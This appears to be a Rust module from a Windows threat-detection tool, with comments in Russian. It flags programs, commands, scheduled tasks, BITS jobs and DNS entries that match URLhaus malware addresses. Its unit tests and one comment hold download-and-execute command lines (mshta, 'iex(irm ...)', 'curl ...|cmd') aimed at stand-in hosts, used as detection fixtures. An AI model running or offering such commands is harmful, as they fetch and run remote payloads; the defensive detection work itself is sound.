//! Сверка с URLhaus (abuse.ch): адреса, с которых раздавали вредоносы за
//! последние 30 дней. Без сети: список скачивается вместе с индикаторами.
//!
//! - откуда скачаны запущенные программы и автозапуск (Mark of the Web);
//! - адреса в командах: «Выполнить» и адресная строка Проводника
//!   (ClickFix), командные строки процессов, задания планировщика, BITS;
//! - имена в DNS-кэше.
//!
//! Совпал полный адрес — ALERT. Совпал только сайт — WARN: в списке много
//! взломанных обычных сайтов. Для DNS путь неизвестен, поэтому берутся
//! только сайты, раздававшие вредонос на момент выгрузки, — и тоже WARN.

use crate::FileInspector;
use serde::Serialize;
use smoky_core::ioc::IocSet;
use smoky_core::snapshot::SystemSnapshot;
use smoky_core::{Finding, Severity};
use std::collections::{BTreeMap, BTreeSet};
use std::sync::LazyLock;

pub const CAT: &str = "Threat Intel";

/// Адрес в команде; `http://` можно не писать (`irm evil.test/a | iex`).
static ADDRESS: LazyLock<regex::Regex> = LazyLock::new(|| {
    regex::Regex::new(
        r#"(?i)(?:(?:https?|ftp)://)?(?:[a-z0-9_-]+\.)+[a-z0-9-]+(?::\d{1,5})?(?:[/?][^\s"'<>|)`]*)?"#,
    )
    .expect("regex")
});

#[derive(Serialize)]
struct Item {
    /// Где нашёлся адрес: «process x.exe (PID 1)», «Run dialog (Win+R)».
    source: String,
    /// Файл или команда.
    what: String,
    host: String,
    #[serde(skip_serializing_if = "String::is_empty")]
    tags: String,
    link: String,
}

/// Находки одного вида: с полным адресом и только с сайтом.
#[derive(Default)]
struct Hits {
    exact: Vec<Item>,
    site: Vec<Item>,
}

impl Hits {
    /// Лучшее совпадение среди адресов: полное, иначе по сайту.
    fn add<'a>(
        &mut self,
        iocs: &IocSet,
        urls: impl Iterator<Item = &'a str>,
        source: &str,
        what: &str,
    ) {
        let mut best = None;
        for u in urls {
            if let Some(h) = iocs.url(u) {
                let exact = h.exact;
                if exact || best.is_none() {
                    best = Some(h);
                }
                if exact {
                    break;
                }
            }
        }
        let Some(h) = best else { return };
        let item = Item {
            source: source.into(),
            what: what.into(),
            tags: h.info.tags.clone(),
            link: format!("https://urlhaus.abuse.ch/host/{}/", h.host),
            host: h.host,
        };
        if h.exact {
            self.exact.push(item);
        } else {
            self.site.push(item);
        }
    }

    fn findings(self, exact: &str, site: &str, mitre: &[&str]) -> Vec<Finding> {
        [
            (self.exact, Severity::Alert, exact),
            (self.site, Severity::Warn, site),
        ]
        .into_iter()
        .filter(|(items, _, _)| !items.is_empty())
        .map(|(items, sev, text)| {
            Finding::new(CAT, sev, format!("{text}: {}", hosts(&items)))
                .with_mitre(mitre.iter().map(|s| s.to_string()).collect())
                .with_data(&items)
        })
        .collect()
    }
}

fn hosts(items: &[Item]) -> String {
    const MAX: usize = 5;
    let set: BTreeSet<&str> = items.iter().map(|i| i.host.as_str()).collect();
    let mut s = set.iter().take(MAX).copied().collect::<Vec<_>>().join(", ");
    if set.len() > MAX {
        s.push_str(&format!(" (+{})", set.len() - MAX));
    }
    s
}

pub fn check(snapshot: &SystemSnapshot, files: &dyn FileInspector, iocs: &IocSet) -> Vec<Finding> {
    if iocs.url_hosts.is_empty() {
        return Vec::new();
    }
    let mut out = Vec::new();

    // Откуда скачаны программы
    let mut programs = Hits::default();
    let mut seen: BTreeMap<String, (String, String)> = BTreeMap::new();
    for p in &snapshot.processes {
        if let Some(exe) = p.exe.as_deref().filter(|e| !e.is_empty()) {
            seen.entry(exe.to_lowercase()).or_insert_with(|| {
                (
                    exe.to_string(),
                    format!("process {} (PID {})", p.name, p.pid),
                )
            });
        }
    }
    for (source, entry, exe) in crate::checks::autorun_exes(snapshot) {
        seen.entry(exe.to_lowercase())
            .or_insert_with(|| (exe.clone(), format!("{source} {entry}")));
    }
    for (path, source) in seen.values() {
        if let Some(z) = files.zone(path) {
            let urls = [z.host_url.as_str(), z.referrer_url.as_str()];
            programs.add(iocs, urls.into_iter(), source, path);
        }
    }
    for s in &snapshot.persistence.startup {
        for z in [&s.zone, &s.target_zone].into_iter().flatten() {
            let urls = [z.host_url.as_str(), z.referrer_url.as_str()];
            let path = format!("{}\\{}", s.folder, s.name);
            programs.add(iocs, urls.into_iter(), "Startup folder", &path);
        }
    }
    out.extend(programs.findings(
        "Programs downloaded from known malware addresses (URLhaus)",
        "Programs downloaded from sites that spread malware (URLhaus), possibly hacked ones",
        &["T1204.002", "T1105"],
    ));

    // Адреса в командах и загрузках
    let mut commands = Hits::default();
    let mut cmd = |source: &str, text: &str| {
        let shown = smoky_core::redact::command_line(text);
        commands.add(
            iocs,
            ADDRESS.find_iter(text).map(|m| m.as_str()),
            source,
            &shown,
        );
    };
    for c in &snapshot.persistence.run_mru {
        cmd("Run dialog (Win+R)", c);
    }
    for c in &snapshot.persistence.typed_paths {
        cmd("Explorer address bar", c);
    }
    for c in &snapshot.persistence.ps_history {
        cmd("PowerShell history", c);
    }
    for p in &snapshot.processes {
        cmd(&format!("process {} (PID {})", p.name, p.pid), &p.cmdline);
    }
    for t in &snapshot.tasks {
        cmd(
            &format!("Scheduled task {}", t.name),
            &format!("{} {}", t.actions, t.arguments),
        );
    }
    for j in &snapshot.bits {
        for f in &j.files {
            cmd(&format!("BITS job {}", j.name), f);
        }
    }
    out.extend(commands.findings(
        "Commands use known malware addresses (URLhaus)",
        "Commands use sites that spread malware (URLhaus), possibly hacked ones",
        &["T1105", "T1059"],
    ));

    // DNS-кэш: известно только имя
    let mut dns: BTreeMap<String, Item> = BTreeMap::new();
    for e in &snapshot.dns {
        for name in [&e.entry, &e.name] {
            let host = name.trim_end_matches('.').to_ascii_lowercase();
            let Some(info) = iocs.url_hosts.get(&host) else {
                continue;
            };
            if info.shared || !info.online {
                continue;
            }
            dns.entry(host.clone()).or_insert_with(|| Item {
                source: "DNS cache".into(),
                what: e.data.clone(),
                tags: info.tags.clone(),
                link: format!("https://urlhaus.abuse.ch/host/{host}/"),
                host,
            });
        }
    }
    if !dns.is_empty() {
        let items: Vec<Item> = dns.into_values().collect();
        out.push(
            Finding::new(
                CAT,
                Severity::Warn,
                format!(
                    "DNS cache contains sites that are spreading malware (URLhaus), possibly hacked ones: {}",
                    hosts(&items)
                ),
            )
            .with_mitre(vec!["T1189".into()])
            .with_data(&items),
        );
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;
    use smoky_core::ioc::UrlHost;
    use smoky_core::motw::ZoneInfo;
    use smoky_core::snapshot::{BitsJob, DnsEntry, ProcessInfo, SignatureInfo};

    struct Zones;
    impl FileInspector for Zones {
        fn signature(&self, _: &str) -> SignatureInfo {
            SignatureInfo::default()
        }
        fn sha256(&self, _: &str) -> Option<String> {
            None
        }
        fn zone(&self, path: &str) -> Option<ZoneInfo> {
            let host_url = match path.rsplit('\\').next()? {
                "bad.exe" => "https://evil.test/a.exe",
                "site.exe" => "https://evil.test/other.exe",
                "hub.exe" => "https://github.com/good/repo/a.exe",
                _ => return None,
            };
            Some(ZoneInfo {
                zone_id: 3,
                host_url: host_url.into(),
                ..Default::default()
            })
        }
    }

    fn iocs() -> IocSet {
        let mut s = IocSet::default();
        for (host, online, shared, url) in [
            ("evil.test", true, false, "/a.exe"),
            ("old.test", false, false, "/x"),
            ("203.0.113.7", true, false, ":8080/i"),
            ("github.com", true, true, "/bad/repo/a.exe"),
        ] {
            s.url_hosts.insert(
                host.into(),
                UrlHost {
                    online,
                    shared,
                    urls: vec![url.into()],
                    ..Default::default()
                },
            );
        }
        s
    }

    fn process(pid: u32, exe: &str, cmdline: &str) -> ProcessInfo {
        ProcessInfo {
            pid,
            name: exe.rsplit('\\').next().unwrap().into(),
            exe: Some(exe.into()),
            cmdline: cmdline.into(),
            ..Default::default()
        }
    }

    #[test]
    fn download_origin_of_programs() {
        let mut s = SystemSnapshot::default();
        s.processes.push(process(1, r"C:\d\hub.exe", ""));
        assert!(check(&s, &Zones, &iocs()).is_empty());
        s.processes.push(process(2, r"C:\d\bad.exe", ""));
        s.processes.push(process(3, r"C:\d\site.exe", ""));
        let f = check(&s, &Zones, &iocs());
        assert_eq!(f.len(), 2, "{f:#?}");
        assert_eq!(f[0].severity, Severity::Alert);
        assert_eq!(f[1].severity, Severity::Warn);
        assert!(f[0].message.ends_with(": evil.test"));
        // Список не скачан — проверка молчит
        assert!(check(&s, &Zones, &IocSet::default()).is_empty());
    }

    #[test]
    fn addresses_in_commands() {
        let run = |text: &str| {
            let mut s = SystemSnapshot::default();
            s.persistence.run_mru = vec![text.into()];
            check(&s, &Zones, &iocs()).first().map(|f| f.severity)
        };
        for bad in [
            "mshta https://evil.test/a.exe",
            r#"powershell -c "iex(irm 'evil.test/a.exe')""#,
            "curl http://203.0.113.7:8080/i|cmd",
            "powershell irm https://github.com/bad/repo/a.exe",
        ] {
            assert_eq!(run(bad), Some(Severity::Alert), "{bad}");
        }
        assert_eq!(run("mshta https://evil.test/new"), Some(Severity::Warn));
        for ok in [
            "notepad a.exe",
            "https://github.com/good/repo",
            r"C:\evil.test.txt",
            "ping notevil.test",
        ] {
            assert_eq!(run(ok), None, "{ok}");
        }

        let mut s = SystemSnapshot::default();
        s.bits.push(BitsJob {
            name: "j".into(),
            state: "Queued".into(),
            files: vec!["https://evil.test/a.exe".into()],
        });
        assert_eq!(check(&s, &Zones, &iocs())[0].severity, Severity::Alert);
    }

    #[test]
    fn dns_only_active_sites() {
        let mut s = SystemSnapshot::default();
        for name in ["evil.test", "old.test", "github.com", "ok.test"] {
            s.dns.push(DnsEntry {
                entry: name.into(),
                name: name.into(),
                data: "203.0.113.1".into(),
                ttl: 1,
            });
        }
        let f = check(&s, &Zones, &iocs());
        assert_eq!(f.len(), 1, "{f:#?}");
        assert_eq!(f[0].severity, Severity::Warn);
        assert!(f[0].message.ends_with(": evil.test"), "{}", f[0].message);
    }
}
